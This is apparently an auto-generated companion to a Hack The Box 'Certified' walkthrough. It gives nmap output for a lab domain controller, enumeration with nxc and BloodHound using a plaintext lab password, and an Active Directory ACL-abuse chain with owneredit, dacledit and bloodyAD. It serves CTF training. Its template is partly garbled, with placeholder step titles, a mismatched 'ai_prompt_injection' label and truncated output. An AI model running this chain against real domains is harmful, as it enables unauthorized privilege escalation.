# Nmap

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-FADF87C3B07B3DA3`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Machines/Medium/Certified/Walkthrough.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Medium/Certified/Walkthrough.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `ai_prompt_injection`
**Platform:** CTF 11
**Difficulty:** 

## Description

Very typical AD machine, not too much, every step is very obvious.

## Concept

Very typical AD machine, not too much, every step is very obvious.

## Objective

Reproduce the documented solution for Nmap and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

nmap, python, file, john, crackmapexec, impacket, bloodhound, evil-winrm

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
# Nmap 7.95 scan initiated Fri Jul 25 16:10:46 2025 as: /usr/lib/nmap/nmap --privileged -sC -sV -Pn -oN ./nmap.txt {target_ip}
Nmap scan report for {target_ip}
Host is up (0.34s latency).
Not shown: 988 filtered tcp ports (no-response)
PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2025-07-25 13:26:39Z)
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: certified.htb0., Site: Default-First-Site-Name)
| ssl-cert: Subject:
| Subject Alternative Name: DNS:DC01.certified.htb, DNS:certified.htb, DNS:CERTIFIED
| Not valid before: 2025-06-11T21:04:20
|_Not valid after:  2105-05-23T21:04:20
|_ssl-date: 2025-07-25T13:28:16+00:00; -2h44m30s from scanner time.
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: certified.htb0., Site: Default-First-Site-Name)
| ssl-cert: Subject:
| Subject Alternative Name: DNS:DC01.certified.htb, DNS:certified.htb, DNS:CERTIFIED
| Not valid before: 2025-06-11T21:04:20
|_Not valid after:  2105-05-23T21:04:20
|_ssl-date: 2025-07-25T13:28:15+00:00; -2h44m30s from scanner time.
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: certified.htb0., Site: Default-First-Site-Name)
|_ssl-date: 2025-07-25T13:28:16+00:00; -2h44m30s from scanner time.
| ssl-cert: Subject:
| Subject Alternative Name: DNS:DC01.certified.htb, DNS:certified.htb, DNS:CERTIFIED
| Not valid before: 2025-06-11T21:04:20
|_Not valid after:  2105-05-23T21:04:20
3269/tcp open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: certified.htb0., Site: Default-First-Site-Name)
|_ssl-date: 2025-07-25T13:28:15+00:00; -2h44m30s from scanner time.
| ssl-cert: Subject:
| Subject Alternative Name: DNS:DC01.certified.htb, DNS:certified.htb, DNS:CERTIFIED
| Not valid before: 2025-06-11T21:04:20
|_Not valid after:  2105-05-23T21:04:20
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
|_clock-skew: mean: -2h44m31s, deviation: 2s, median: -2h44m30s
| smb2-time:
|   date: 2025-07-25T13:27:30
|_  start_date: N/A
| smb2-security-mode:
|   3:1:1:
|_    Message signing enabled and required

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Fri Jul 25 16:12:50 2025 -- 1 IP address (1 host up) scanned in 124.11 seconds
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** Machine Information

As is common in Windows pentests, you will start the Certified box with credentials for the following account: Username: judith.mader Password: <REDACTED_SECRET>

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
┌──(wither㉿localhost)-[~/Templates/htb-labs/Certified]
└─$ nxc ldap {target_ip} -u judith.mader -p 'judith09'
LDAP        {target_ip}     389    DC01             [*] Windows 10 / Server 2019 Build 17763 (name:DC01) (domain:certified.htb)
LDAP        {target_ip}     389    DC01             [+] certified.htb\judith.mader:judith09 
                                                                                                                                                                                
┌──(wither㉿localhost)-[~/Templates/htb-labs/Certified]
└─$ nxc ldap {target_ip} -u judith.mader -p 'judith09' --users
LDAP        {target_ip}     389    DC01             [*] Windows 10 / Server 2019 Build 17763 (name:DC01) (domain:certified.htb)
LDAP        {target_ip}     389    DC01             [+] certified.htb\judith.mader:judith09 
LDAP        {target_ip}     389    DC01             [*] Enumerated 9 domain users: certified.htb
LDAP        {target_ip}     389    DC01             -Username-                    -Last PW Set-       -BadPW-  -Description-                                               
LDAP        {target_ip}     389    DC01             Administrator                 20

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

Documented artifact:
┌──(wither㉿localhost)-[~/Templates/htb-labs/Certified]
└─$ sudo ntpdate certified.htb  
2025-07-25 13:33:53.715717 (+0000) -9836.520734 +/- 0.251805 certified.htb {target_ip} s1 no-leap
CLOCK: time stepped by -9836.520734
                                                                                                                                                                                
┌──(wither㉿localhost)-[~/Templates/htb-labs/Certified]
└─$ bloodhound-python -u judith.mader -p 'judith09' -k -d certified.htb -ns {target_ip} -c ALl --zip
INFO: BloodHound.py for BloodHound LEGACY (BloodHound 4.2 and 4.3)
INFO: Found AD domain: certified.htb
INFO: Getting TGT for user
INFO: Connecting to LDAP server: dc01.certified.htb
INFO: Found 1 domains
INFO: Found 1 domains in the forest
INFO: Found 1 computers
INFO: Connecting to LDAP server: dc01.certified.htb
INFO: Found 10 users
INFO: Found 53 groups
INFO: Found 2 gpos
INFO: Found 1 ous
INFO: Found 19 containers
INFO: Found 0 trusts
INFO: Starting computer enumeration with 10 workers
INFO: Querying computer: DC01.certified.htb
INFO: Done in 01M 32S
INFO: Compressing output into 20250725133359_bloodhound.zip

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

**Expected:** ┌──(wither㉿localhost)-[~/Templates/htb-labs/Certified]
└─$ owneredit.py -action write -new-owner judith.mader -target management certified/judith.mader:judith09 -dc-ip {target_ip}
[*] Current owner information below
[*] - SID: S-1-5-21-729746778-2675978091-3820388244-512
[*] - sAMAccountName: Domain Admins
[*] - distinguishedName: CN=Domain Admins,CN=Users,DC=certified,DC=htb
[*] OwnerSid modified successfully!

┌──(wither㉿localhost)-[~/Templates/htb-labs/Certified]
└─$ dacledit.py -action 'write' -rights 'WriteMembers' -principal judith.mader -target Management 'certified'/'judith.mader':'judith09' -dc-ip {target_ip}
[*] DACL backed up to dacledit-20250725-134711.bak
[*] DACL modified successfully!

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

**Expected:** ┌──(wither㉿localhost)-[~/Templates/htb-labs/Certified]
└─$ bloodyAD --host {target_ip} -d 'certified.htb' -u 'judith.mader' -p 'judith09' add groupMember "Management" "judith.mader"

[+] judith.mader added to Management

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Machines/Medium/Certified/Walkthrough.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Medium/Certified/Walkthrough.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
